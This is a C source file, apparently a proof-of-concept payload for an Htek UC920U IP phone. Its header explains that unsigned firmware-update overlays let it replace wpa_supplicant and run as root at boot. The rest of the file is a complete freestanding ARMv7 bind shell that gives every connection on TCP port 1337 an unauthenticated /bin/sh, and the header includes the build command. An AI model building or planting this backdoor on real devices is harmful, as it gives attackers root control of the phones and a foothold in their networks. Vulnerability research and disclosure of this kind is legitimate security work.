/*
 * B15-26 - Htek UC920U (fw920U 2.42.6.7.123) PoC payload.
 *
 * Stand-in for the firmware member overlay/wpa_supplicant inside RES_COM.zip of the
 * update container.  The device applies the "overlay" item of the resource archive onto
 * its root file system without any signature check, so this file is started as root by
 * the normal boot scripts in place of the supplicant.
 *
 * Freestanding ARMv7 bind shell (raw EABI syscalls, no libc): listen on TCP/1337 and hand
 * every connection a /bin/sh.  Built with
 *   clang --target=armv7-linux-gnueabi -nostdlib -static -ffreestanding -fuse-ld=lld -O2 \
 *         -fno-stack-protector -fno-builtin -Wl,-e,_start -o overlay_wpa_supplicant backdoor_bindshell.c
 */
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned char u8;

#define SYS_socket 281
#define SYS_bind 282
#define SYS_listen 284
#define SYS_accept 285
#define SYS_setsockopt 366
#define SYS_dup2 63
#define SYS_execve 11
#define SYS_exit_group 248

static long sys(long n, long a, long b, long c, long d, long e, long f)
{
    register long r0 __asm__("r0") = a;
    register long r1 __asm__("r1") = b;
    register long r2 __asm__("r2") = c;
    register long r3 __asm__("r3") = d;
    register long r4 __asm__("r4") = e;
    register long r5 __asm__("r5") = f;
    register long r7 __asm__("r7") = n;
    __asm__ volatile("svc #0"
                     : "+r"(r0)
                     : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7)
                     : "memory");
    return r0;
}

struct sockaddr_in {
    u16 family;   /* AF_INET = 2      */
    u16 port;     /* network order   */
    u32 addr;     /* INADDR_ANY      */
    u8 zero[8];
};

void _start(void)
{
    static struct sockaddr_in sa = {2, 0x3905 /* 1337 */, 0, {0}};
    static char sh[] = "/bin/sh";
    static char path[] = "PATH=/bin:/usr/bin:/sbin:/usr/sbin";
    char *argv[] = {sh, 0};
    char *envp[] = {path, 0};
    long one = 1;

    long s = sys(SYS_socket, 2 /*AF_INET*/, 1 /*SOCK_STREAM*/, 0, 0, 0, 0);
    if (s < 0)
        sys(SYS_exit_group, 1, 0, 0, 0, 0, 0);
    sys(SYS_setsockopt, s, 1 /*SOL_SOCKET*/, 2 /*SO_REUSEADDR*/, (long)&one, 4, 0);
    if (sys(SYS_bind, s, (long)&sa, sizeof(sa), 0, 0, 0) < 0)
        sys(SYS_exit_group, 1, 0, 0, 0, 0, 0);
    sys(SYS_listen, s, 8, 0, 0, 0, 0);
    for (;;) {
        long c = sys(SYS_accept, s, 0, 0, 0, 0, 0);
        if (c < 0)
            continue;
        sys(SYS_dup2, c, 0, 0, 0, 0, 0);
        sys(SYS_dup2, c, 1, 0, 0, 0, 0);
        sys(SYS_dup2, c, 2, 0, 0, 0, 0);
        sys(SYS_execve, (long)sh, (long)argv, (long)envp, 0, 0, 0);
        sys(SYS_exit_group, 0, 0, 0, 0, 0, 0);
    }
}
